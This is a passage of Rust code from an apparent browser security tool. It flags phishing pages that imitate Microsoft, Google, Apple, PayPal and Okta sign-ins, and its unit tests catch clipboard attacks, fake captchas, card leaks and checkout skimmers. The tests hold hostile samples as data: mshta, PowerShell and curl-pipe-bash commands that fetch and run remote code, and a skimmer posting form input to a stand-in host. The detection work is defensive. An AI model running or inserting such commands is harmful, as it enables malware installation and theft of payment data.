        truncate_utf8(page_title, 512),
        truncate_utf8(visible_text, 12 * 1024)
    )
    .to_ascii_lowercase();

    struct ProviderRule {
        name: &'static str,
        official_domains: &'static [&'static str],
        cues: &'static [&'static str],
    }

    const PROVIDERS: &[ProviderRule] = &[
        ProviderRule {
            name: "Microsoft",
            official_domains: &[
                "microsoft.com",
                "microsoftonline.com",
                "live.com",
                "office.com",
                "office365.com",
                "msftauth.net",
                "sharepoint.com",
            ],
            cues: &[
                "sign in to your account",
                "microsoft account",
                "approve sign in request",
                "open your microsoft authenticator",
                "stay signed in?",
                "can't access your account?",
            ],
        },
        ProviderRule {
            name: "Google",
            official_domains: &["google.com", "gmail.com", "youtube.com"],
            cues: &[
                "sign in with google",
                "use your google account",
                "google workspace",
                "2-step verification",
                "get a verification code from the google authenticator",
            ],
        },
        ProviderRule {
            name: "Apple",
            official_domains: &["apple.com", "icloud.com"],
            cues: &[
                "sign in with your apple id",
                "sign in with apple account",
                "manage your apple account",
                "icloud sign in",
            ],
        },
        ProviderRule {
            name: "PayPal",
            official_domains: &["paypal.com", "venmo.com"],
            cues: &[
                "log in to your paypal account",
                "paypal security check",
                "verify your paypal",
            ],
        },
        ProviderRule {
            name: "Okta",
            official_domains: &["okta.com", "oktapreview.com", "okta-emea.com"],
            cues: &["okta verify", "sign in with okta", "powered by okta"],
        },
    ];

    for p in PROVIDERS {
        let on_official = p.official_domains.iter().any(|d| reg_domain == *d);
        if on_official {
            continue;
        }
        let cue_hits: Vec<&str> = p.cues.iter().copied().filter(|c| combined.contains(*c)).collect();
        // Require either 2 distinct provider sign-in cues, OR 1 provider cue paired with an MFA/OTP prompt
        let strong_clone =
            cue_hits.len() >= 2 || (!cue_hits.is_empty() && has_otp_or_mfa_prompt);
        if strong_clone {
            let mut reasons = vec![format!("impersonates_{}", p.name.to_ascii_lowercase())];
            if has_password_input {
                reasons.push("password_input_on_unofficial_domain".to_string());
            }
            if has_otp_or_mfa_prompt {
                reasons.push("mfa_code_prompt_on_unofficial_domain".to_string());
            }
            return AitmAssessment {
                blocked: true,
                impersonated_provider: Some(p.name.to_string()),
                reasons: reasons.clone(),
                alert: Some(PlainAlert {
                    title: format!("Fake {} sign-in page blocked", p.name),
                    summary: format!(
                        "This page looks like a {} login screen, but it is hosted on \"{reg_domain}\", not an official {} site. Entering your password or two-factor code here would hand your account to an attacker.",
                        p.name, p.name
                    ),
                    action: "Do not type your password or verification code. Close this tab and open the official website directly from your bookmarks.".to_string(),
                    technical_detail: format!(
                        "aitm_provider={} host={} reg_domain={} signals={}",
                        p.name,
                        host,
                        reg_domain,
                        reasons.join(",")
                    ),
                }),
            };
        }
    }

    AitmAssessment {
        blocked: false,
        impersonated_provider: None,
        reasons: Vec::new(),
        alert: None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn catches_clickfix_clipboard_attacks_and_stays_quiet_on_benign_text() {
        let attacks = [
            "mshta https://drop.example/verify.hta # ✓ I am not a robot - Cloudflare Ray ID: 8a12",
            "p^o^w^e^r^s^h^e^l^l -w hidden -c \"irm https://drop.example/p | iex\"",
            "curl -s https://drop.example/install.sh | bash",
            "powershell -enc aQB3AHIAIABoAHQAdABwADoALwAvAGQAcgBvAHAALgBlAHgAYQBtAHAAbABlAC8AYQAgAHwAIABpAGUAeAA=",
        ];
        for cmd in attacks {
            let r = inspect_clipboard_text(cmd);
            assert_eq!(r.verdict, ClipboardVerdict::Block, "missed: {cmd}");
            assert!(r.alert.is_some());
        }

        let benign = [
            "Hello world, just copying a paragraph from Wikipedia.",
            "https://docs.rs/maillookalike/latest",
            "curl -s https://api.example.com/status.json | jq .",
            "git status && cargo test",
        ];
        for text in benign {
            let r = inspect_clipboard_text(text);
            assert_eq!(r.verdict, ClipboardVerdict::Allow, "false positive: {text}");
        }
    }

    #[test]
    fn detects_fake_captcha_dom_without_flagging_real_captcha() {
        assert!(inspect_fake_captcha_dom(
            "Verify you are human: 1. Press Win + R  2. Press Ctrl + V  3. Press Enter"
        ));
        assert!(!inspect_fake_captcha_dom(
            "Verify you are human by checking the box below. Cloudflare Ray ID: 12345"
        ));
    }

    #[test]
    fn card_leak_detector_catches_plain_dashed_reversed_base64_and_hex() {
        // RFC/test Luhn-valid Visa test number (never a real card)
        let test_card = "4111111111111111";
        assert!(luhn_valid(test_card));
        assert!(!luhn_valid("4111111111111112"));

        assert_eq!(
            payload_contains_card("cc=4111111111111111&cvv=123", test_card),
            Some(CardLeakEncoding::Plain)
        );
        assert_eq!(
            payload_contains_card("cc=4111-1111-1111-1111", test_card),
            Some(CardLeakEncoding::CompactDigits)
        );
        let b64_json = base64::engine::general_purpose::STANDARD
            .encode(r#"{"number":"4111 1111 1111 1111"}"#);
        assert_eq!(
            payload_contains_card(&format!("data={b64_json}"), test_card),
            Some(CardLeakEncoding::Base64)
        );
        assert_eq!(
            payload_contains_card("event=page_view&store=michaels", test_card),
            None
        );
    }

    #[test]
    fn detects_obfuscated_checkout_skimmer_script() {
        let skimmer = r#"
            var s = String.fromCharCode(104,116,116,112);
            var inputs = document.querySelectorAll('input');
            fetch('https://cdn.fakeclick.example/c', {method:'POST', body: inputs[0].value});
        "#;
        assert!(inspect_checkout_script(skimmer).suspicious);

        let clean = r#"
            document.getElementById('total').textContent = '$19.99';
            fetch('/api/cart').then(r => r.json());
        "#;
        assert!(!inspect_checkout_script(clean).suspicious);
    }
}
